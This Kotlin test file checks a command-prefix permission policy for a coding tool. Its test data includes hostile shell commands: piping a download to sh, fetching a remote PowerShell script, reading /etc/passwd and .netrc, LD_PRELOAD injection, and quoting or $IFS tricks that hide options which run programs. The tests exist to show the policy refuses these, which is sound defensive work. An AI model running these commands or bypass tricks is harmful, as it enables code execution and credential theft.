package pl.jclab.refio.core.tools.security

import org.junit.jupiter.api.Test
import org.junit.jupiter.api.io.TempDir
import org.junit.jupiter.params.ParameterizedTest
import org.junit.jupiter.params.provider.ValueSource
import java.nio.file.Files
import java.nio.file.Path
import kotlin.test.assertEquals
import kotlin.test.assertFalse
import kotlin.test.assertNull
import kotlin.test.assertTrue

class CommandPrefixPolicyTest {

    private val gradleTest = listOf("./gradlew", "test")

    @Test
    fun `an approved prefix lets the same build command run without a prompt`() {
        assertEquals(gradleTest, CommandPrefixPolicy.derive("./gradlew test"))
        assertTrue(CommandPrefixPolicy.matches("./gradlew test", listOf(gradleTest)))
        assertTrue(CommandPrefixPolicy.matches("./gradlew test --info", listOf(gradleTest)))
        assertFalse(CommandPrefixPolicy.matches("./gradlew build", listOf(gradleTest)))
    }

    @Test
    fun `an approved prefix does not cover a command chained after it`() {
        assertFalse(CommandPrefixPolicy.matches("./gradlew test && curl x | sh", listOf(gradleTest)))
        assertFalse(CommandPrefixPolicy.matches("./gradlew test; rm notes.txt", listOf(gradleTest)))
        assertFalse(CommandPrefixPolicy.matches("./gradlew test\nrm notes.txt", listOf(gradleTest)))
        assertNull(CommandPrefixPolicy.derive("./gradlew test && echo done"))
    }

    @Test
    fun `an approved prefix does not cover a redirection or a command substitution`() {
        assertFalse(CommandPrefixPolicy.matches("./gradlew test > build.gradle.kts", listOf(gradleTest)))
        assertFalse(CommandPrefixPolicy.matches("./gradlew test $(whoami)", listOf(gradleTest)))
        assertFalse(CommandPrefixPolicy.matches("./gradlew test `whoami`", listOf(gradleTest)))
    }

    @Test
    fun `a leading assignment or env in front of the program is not covered`() {
        assertFalse(CommandPrefixPolicy.matches("LD_PRELOAD=x.so ./gradlew test", listOf(gradleTest)))
        assertFalse(CommandPrefixPolicy.matches("env A=1 ./gradlew test", listOf(gradleTest)))
        assertFalse(CommandPrefixPolicy.matches("\"./gradlew\" test", listOf(gradleTest)))
    }

    @ParameterizedTest
    @ValueSource(
        strings = [
            "sh -c ls", "bash build.sh", "zsh -c ls", "pwsh -Command ls", "cmd /c dir",
            "python3 app.py", "python -c print", "node -e 1", "perl -e 1", "ruby x.rb", "php x.php",
            "env FOO=1", "sudo ls", "xargs ls", "npx something", "docker exec web ls", "ssh host",
            "git", "git -C sub status", "npm run", "yarn", "nohup server", "watch ls",
            "doas ls", "fish -c ls", "make", "tar xf a.tar", "zip -r a.zip src",
            "unzip a.zip", "caffeinate run", "flock lock run", "script log", "taskset 1 run",
            "unbuffer run", "parallel run", "entr run", "open file", "xdg-open file", "strace run",
            "gdb run", "unshare run", "nsenter run", "arch run", "xcrun run", "cargo",
        ]
    )
    fun `a prefix is never derived for a shell, an interpreter, env, sudo or bare git`(command: String) {
        assertNull(CommandPrefixPolicy.derive(command), "derived a prefix for '$command'")
    }

    @Test
    fun `every banned program is refused as a prefix with or without a subcommand`() {
        for (program in CommandPrefixPolicy.BANNED_PROGRAMS) {
            assertFalse(CommandPrefixPolicy.isAllowedPrefix(listOf(program)), program)
            assertFalse(CommandPrefixPolicy.isAllowedPrefix(listOf(program, "run")), "$program run")
        }
    }

    @Test
    fun `a program whose subcommand decides what it does is never a one-word prefix`() {
        for (program in CommandPrefixPolicy.NEEDS_SUBCOMMAND) {
            assertFalse(CommandPrefixPolicy.isAllowedPrefix(listOf(program)), program)
        }
        assertTrue(CommandPrefixPolicy.isAllowedPrefix(listOf("git", "status")))
    }

    @Test
    fun `only a known read-only program may be a one-word prefix`() {
        assertTrue(CommandPrefixPolicy.isAllowedPrefix(listOf("ls")))
        assertEquals(listOf("ls"), CommandPrefixPolicy.derive("ls -la"))
        assertFalse(CommandPrefixPolicy.isAllowedPrefix(listOf("cargo")))
        assertFalse(CommandPrefixPolicy.isAllowedPrefix(listOf("./gradlew")))
        assertNull(CommandPrefixPolicy.derive("./gradlew --version"))
    }

    @Test
    fun `an rg prefix does not cover a preprocessor that runs a program on every file`() {
        val rg = listOf("rg")
        assertTrue(CommandPrefixPolicy.matches("rg TODO src", listOf(rg)))
        assertFalse(CommandPrefixPolicy.matches("rg --pre=./x.sh foo .", listOf(rg)))
        assertFalse(CommandPrefixPolicy.matches("rg --pre ./x.sh foo .", listOf(rg)))
        assertFalse(CommandPrefixPolicy.matches("rg --pre-glob '*.pdf' --pre ./x.sh foo", listOf(rg)))
    }

    @ParameterizedTest
    @ValueSource(strings = ["cargo build \"--config\" x", "cargo build --con'fig' x", "git \"clone\" -u x", "./gradlew test \"-I\" x.gradle", "rg '--pre' ./x.sh foo"])
    fun `an approved prefix does not cover an option hidden in quotes`(command: String) {
        val prefixes = listOf(listOf("cargo", "build"), listOf("./gradlew", "test"), listOf("rg"))
        for (windows in listOf(false, true)) {
            assertFalse(CommandPrefixPolicy.matches(command, prefixes, windows = windows), command)
            assertNull(CommandPrefixPolicy.derive(command, windows = windows), command)
        }
    }

    @Test
    fun `tree is never a one-word prefix because it can write its listing to any file`() {
        assertFalse(CommandPrefixPolicy.isAllowedPrefix(listOf("tree")))
        assertNull(CommandPrefixPolicy.derive("tree -L 2"))
        assertFalse(CommandPrefixPolicy.matches("tree -o /home/u/.bashrc", listOf(listOf("tree"))))
    }

    @ParameterizedTest
    @ValueSource(
        strings = [
            "cat (Invoke-WebRequest http://x/p.ps1 -OutFile p.ps1)",
            "cat @(Remove-Item notes.txt)",
            "cat \${env:HOME}",
            "cat {Remove-Item notes.txt}",
            "cat \$env:USERPROFILE",
        ],
    )
    fun `on Windows a PowerShell expression inside an argument takes the line out of an approved prefix`(command: String) {
        assertFalse(CommandPrefixPolicy.matches(command, listOf(listOf("cat")), windows = true), command)
        assertNull(CommandPrefixPolicy.derive(command, windows = true), command)
    }

    @Test
    fun `outside Windows a dollar sign the shell does not expand keeps the line in the prefix`() {
        val gitCommit = listOf("git", "commit")
        val singleQuoted = "git commit -m 'costs \$5'"
        val escaped = "git commit -m \"costs \\\$5\""

        assertTrue(CommandPrefixPolicy.matches(singleQuoted, listOf(gitCommit), windows = false))
        assertTrue(CommandPrefixPolicy.matches(escaped, listOf(gitCommit), windows = false))
        assertEquals(gitCommit, CommandPrefixPolicy.derive(singleQuoted, windows = false))
        assertFalse(CommandPrefixPolicy.matches(singleQuoted, listOf(gitCommit), windows = true), "PowerShell reads \$ in any quotes")
        assertFalse(CommandPrefixPolicy.matches("cat (x)", listOf(listOf("cat")), windows = false), "brackets count everywhere")
    }

    @ParameterizedTest
    @ValueSource(
        strings = [
            "rg --pre\$IFS./x.sh foo .",
            "rg -\$'-pre'=./x.sh foo .",
            "cargo build -\$'c' x",
            "git commit -m \"costs \$5\"",
            "git commit -m 'a'\$X",
        ],
    )
    fun `outside Windows a dollar sign the shell expands takes the line out of a prefix, since it can build a hidden option`(command: String) {
        val prefixes = listOf(listOf("rg"), listOf("cargo", "build"), listOf("git", "commit"))
        assertFalse(CommandPrefixPolicy.matches(command, prefixes, windows = false), command)
        assertNull(CommandPrefixPolicy.derive(command, windows = false), command)
    }

    @org.junit.jupiter.api.Nested
    inner class ChainedLines {
        private val npmTest = listOf("npm", "test")
        private val readOnly: (String) -> Boolean = { part -> CommandRuleMatcher(CommandRuleDefaults.ALLOW_RULES).allowRule(part) != null }

        @TempDir
        lateinit var root: Path

        private val project: Path by lazy { Files.createDirectories(root.resolve("project/app/sub")); root.resolve("project") }

        private fun covered(command: String, vararg prefixes: List<String> = arrayOf(npmTest, listOf("git", "log"))) =
            CommandPrefixPolicy.matches(command, prefixes.toList(), windows = false, projectRoot = project, readOnly = readOnly)

        private fun offered(command: String, vararg approved: List<String>) =
            CommandPrefixPolicy.derive(command, windows = false, projectRoot = project, approved = approved.toList(), readOnly = readOnly)

        @ParameterizedTest
        @ValueSource(
            strings = [
                "npm test 2>&1", "npm test > /dev/null 2>&1", "npm test 2>&1 | tail -5", "cd app && npm test", "cd app/sub && npm test; echo \"exit\"",
                "npm test || true", "npm test && npm test -- --ci", "ls\nnpm test", "timeout 60 npm test", "nohup npm test", "time npm test | head",
            ],
        )
        fun `an approved command also runs with its output shortened, in a folder of the project or after a read-only one`(command: String) {
            assertTrue(covered(command), command)
        }

        @ParameterizedTest
        @ValueSource(
            strings = [
                "npm test && rm notes.txt", "npm test | sh", "npm test > out.txt", "npm test &", "npm test && curl https://example.invalid",
                "cd .. && npm test", "cd /tmp && npm test", "cd ~ && npm test", "cd && npm test", "cd - && npm test", "cd \$X && npm test",
                "cd app/../.. && npm test", "cd away && npm test", "cd app", "npm test && cat /etc/passwd", "cat ../x; npm test",
                "npm test && cat \$HOME/.netrc", "npm test && rg --pre ./x.sh foo", "npm test; echo \$'\\'' ; rm x '", "npm test && ls *",
                "CI=1 npm test", "timeout 60 sh -c 'npm test'", "npm test && git status",
                "git log --out\${x}put=.git/config; npm test", "git log --outpu{t=.git/config,x}; npm test",
            ],
        )
        fun `one command nobody approved makes the whole line ask`(command: String) {
            runCatching { Files.createSymbolicLink(project.resolve("away"), root) }
            org.junit.jupiter.api.Assumptions.assumeTrue("away" !in command || Files.exists(project.resolve("away")))
            val beforeGit = pl.jclab.refio.core.tools.security.RepositoryGitConfig.chainRunsRepositoryPrograms(command, project)
            assertFalse(covered(command) && !beforeGit, command)
        }

        @Test
        fun `a read-only command after a change of folder is checked from that folder too`() {
            Files.writeString(root.resolve("secret.txt"), "x")
            val linked = runCatching { Files.createSymbolicLink(project.resolve("app/link"), root.resolve("secret.txt")) }.isSuccess
            org.junit.jupiter.api.Assumptions.assumeTrue(linked, "this system does not let the test create a symbolic link")

            assertTrue(CommandPrefixPolicy.runsWithoutAsking("cd app && cat notes.txt", windows = false, projectRoot = project))
            assertFalse(CommandPrefixPolicy.runsWithoutAsking("cd app && cat link", windows = false, projectRoot = project))
            assertFalse(CommandPrefixPolicy.runsWithoutAsking("cd app; cd sub; cat ../link", windows = false, projectRoot = project))
        }

        @Test
        fun `a program named by a path is another file after a change of folder`() {
            assertTrue(covered("./gradlew test 2>&1 | tail -20", gradleTest))
            assertTrue(covered("cd . && ./gradlew test", gradleTest))
            assertFalse(covered("cd app && ./gradlew test", gradleTest))
        }

        @Test
        fun `a chain with nothing but read-only commands is no matter for a prefix`() {
            assertFalse(covered("ls | head"))
        }

        @Test
        fun `the prompt offers the prefix of the only command that still needs an approval`() {
            assertEquals(npmTest, offered("cd app && npm test 2>&1 | tail -5"))
            assertEquals(npmTest, offered("timeout 60 npm test"))
            assertNull(offered("npm test && cargo build"), "one prefix would not stop the line from asking")
            assertEquals(listOf("cargo", "build"), offered("npm test && cargo build", npmTest))
            assertNull(offered("npm test && rm notes.txt", npmTest))
            assertNull(offered("npm test > out.txt"))
            assertNull(offered("cd .. && npm test"))
        }

        @Test
        fun `on Windows a chained line still asks`() {
            assertFalse(CommandPrefixPolicy.matches("npm test 2>&1", listOf(npmTest), windows = true, projectRoot = project, readOnly = readOnly))
            assertNull(CommandPrefixPolicy.derive("npm test | tail", windows = true, projectRoot = project, readOnly = readOnly))
        }
    }

    @Test
    fun `make is never trusted as a bare prefix`() {
        assertFalse(CommandPrefixPolicy.isAllowedPrefix(listOf("make")))
        assertNull(CommandPrefixPolicy.derive("make"))
        assertNull(CommandPrefixPolicy.derive("make -j4"))
        assertFalse(CommandPrefixPolicy.matches("make", listOf(listOf("make"))))
        assertEquals(listOf("make", "build"), CommandPrefixPolicy.derive("make build"))
    }

    @Test
    fun `tar prefix does not approve a to-command`() {
        assertFalse(CommandPrefixPolicy.isAllowedPrefix(listOf("tar", "xf")))
        assertFalse(CommandPrefixPolicy.matches("tar xf a.tar --to-command=sh", listOf(listOf("tar", "xf"))))
        assertFalse(CommandPrefixPolicy.matches("tar -xf a.tar --checkpoint-action=exec=sh", listOf(listOf("tar"))))
    }

    @Test
    fun `find with exec is not covered by a find prefix`() {
        assertFalse(CommandPrefixPolicy.matches("find . -exec touch x +", listOf(listOf("find", "."))))
        assertNull(CommandPrefixPolicy.derive("find . -name x"))
    }

    @Test
    fun `an option that runs another program takes the line out of any prefix`() {
        val cargoBuild = listOf("cargo", "build")
        assertTrue(CommandPrefixPolicy.matches("cargo build --release", listOf(cargoBuild)))
        assertFalse(CommandPrefixPolicy.matches("cargo build -c x", listOf(cargoBuild)))
        assertFalse(CommandPrefixPolicy.matches("cargo build --exec=x", listOf(cargoBuild)))
        assertNull(CommandPrefixPolicy.derive("cargo build -e x"))
    }

    @Test
    fun `npm run keeps the script name in the prefix`() {
        assertEquals(listOf("npm", "run", "build"), CommandPrefixPolicy.derive("npm run build"))
        assertFalse(CommandPrefixPolicy.isAllowedPrefix(listOf("npm", "run")))
        assertFalse(CommandPrefixPolicy.matches("npm run lint", listOf(listOf("npm", "run", "build"))))
    }

    @Test
    fun `a prefix is never derived from an absolute path outside system bin directories`() {
        assertNull(CommandPrefixPolicy.derive("/tmp/docker restart web"))
        assertNull(CommandPrefixPolicy.derive("/opt/tools/build run"))
        assertNull(CommandPrefixPolicy.derive("~/bin/tool run"))
        assertNull(CommandPrefixPolicy.derive("../other/gradlew test"))
        assertEquals(listOf("/usr/bin/cargo", "build"), CommandPrefixPolicy.derive("/usr/bin/cargo build"))
        assertEquals(listOf("bin/check", "all"), CommandPrefixPolicy.derive("bin/check all"))
    }

    @Test
    fun `a blocked command stays blocked even when an approved prefix matches it`() {
        val gitReset = listOf("git", "reset")
        assertTrue(CommandPrefixPolicy.isAllowedPrefix(gitReset))
        assertTrue(CommandPrefixPolicy.matches("git reset HEAD~1", listOf(gitReset)))
        assertFalse(CommandPrefixPolicy.matches("git reset --hard", listOf(gitReset)))
        assertNull(CommandPrefixPolicy.derive("git reset --hard"))
    }

    @Test
    fun `a user block rule also keeps a command out of an approved prefix`() {
        val userRules = listOf(CommandRule("^cargo\\s+publish", RuleAction.BLOCK, "no publishing"))
        val matcher = CommandRuleMatcher(CommandRuleDefaults.BLOCK_RULES) { userRules }
        val cargoPublish = listOf("cargo", "publish")
        assertFalse(CommandPrefixPolicy.matches("cargo publish --dry-run", listOf(cargoPublish), matcher))
        assertNull(CommandPrefixPolicy.derive("cargo publish", matcher))
        assertTrue(CommandPrefixPolicy.matches("cargo publish --dry-run", listOf(cargoPublish)))
    }

    @Test
    fun `a stored banned prefix is dropped when the value is read`() {
        val stored = """{"p1": [["./gradlew","test"], ["bash"], ["git"]], "p2": [["sudo","ls"]]}"""
        assertEquals(mapOf("p1" to listOf(gradleTest)), CommandPrefixPolicy.parseStored(stored))
        assertNull(CommandPrefixPolicy.parseStored("not json"))
    }

    @Test
    fun `the stored value survives a write and a read`() {
        val value = mapOf("p1" to listOf(gradleTest, listOf("npm", "run", "build")))
        assertEquals(value, CommandPrefixPolicy.parseStored(CommandPrefixPolicy.serializeStored(value)))
    }

    @org.junit.jupiter.api.Nested
    inner class ProgramOptionsThatRunPrograms {
        private val fetch = listOf("git", "fetch")

        @Test
        fun `an approved git prefix does not cover an option that names the program git runs`() {
            assertFalse(CommandPrefixPolicy.matches("git fetch --upload-pack=./x.sh origin", listOf(fetch), windows = false))
            assertFalse(CommandPrefixPolicy.matches("git fetch --upload-p=./x.sh origin", listOf(fetch), windows = false))
            assertFalse(CommandPrefixPolicy.matches("git rebase -ix main", listOf(listOf("git", "rebase")), windows = false))
            assertFalse(CommandPrefixPolicy.matches("npm test --script-shell=./x.sh", listOf(listOf("npm", "test")), windows = false))
            assertFalse(CommandPrefixPolicy.matches("python -cprint(1)", listOf(listOf("python")), windows = false))
            assertTrue(CommandPrefixPolicy.matches("git fetch origin main", listOf(fetch), windows = false))
            assertTrue(CommandPrefixPolicy.matches("git diff -u", listOf(listOf("git", "diff")), windows = false), "-u prints a patch here")
        }

        @Test
        fun `an unquoted glob is not covered on POSIX, where the shell expands it into names nobody saw`() {
            val gradle = listOf("./gradlew", "test")
            assertFalse(CommandPrefixPolicy.matches("./gradlew test *", listOf(gradle), windows = false))
            assertTrue(CommandPrefixPolicy.matches("./gradlew test --tests '*Foo*'", listOf(gradle), windows = false))
        }
    }

    @Test
    fun `a file whose lines become arguments asks on Windows, a word that only looks like one does not`(@TempDir project: Path) {
        Files.writeString(project.resolve("args.txt"), "../secret.txt")

        assertFalse(CommandPrefixPolicy.runsWithoutAsking("head '@args.txt'", windows = true, projectRoot = project))
        assertTrue(CommandPrefixPolicy.runsWithoutAsking("grep '@Test' src", windows = true, projectRoot = project))
    }

    @Test
    fun `a no-break space is part of a file name for sh, so the name is checked whole`() {
        assertTrue(CommandPrefixPolicy.runsWithoutAsking("cat \"a\"\u00a0../b", windows = false))
        assertFalse(CommandPrefixPolicy.runsWithoutAsking("cat \"a\"\u00a0../b", windows = true))
    }
}
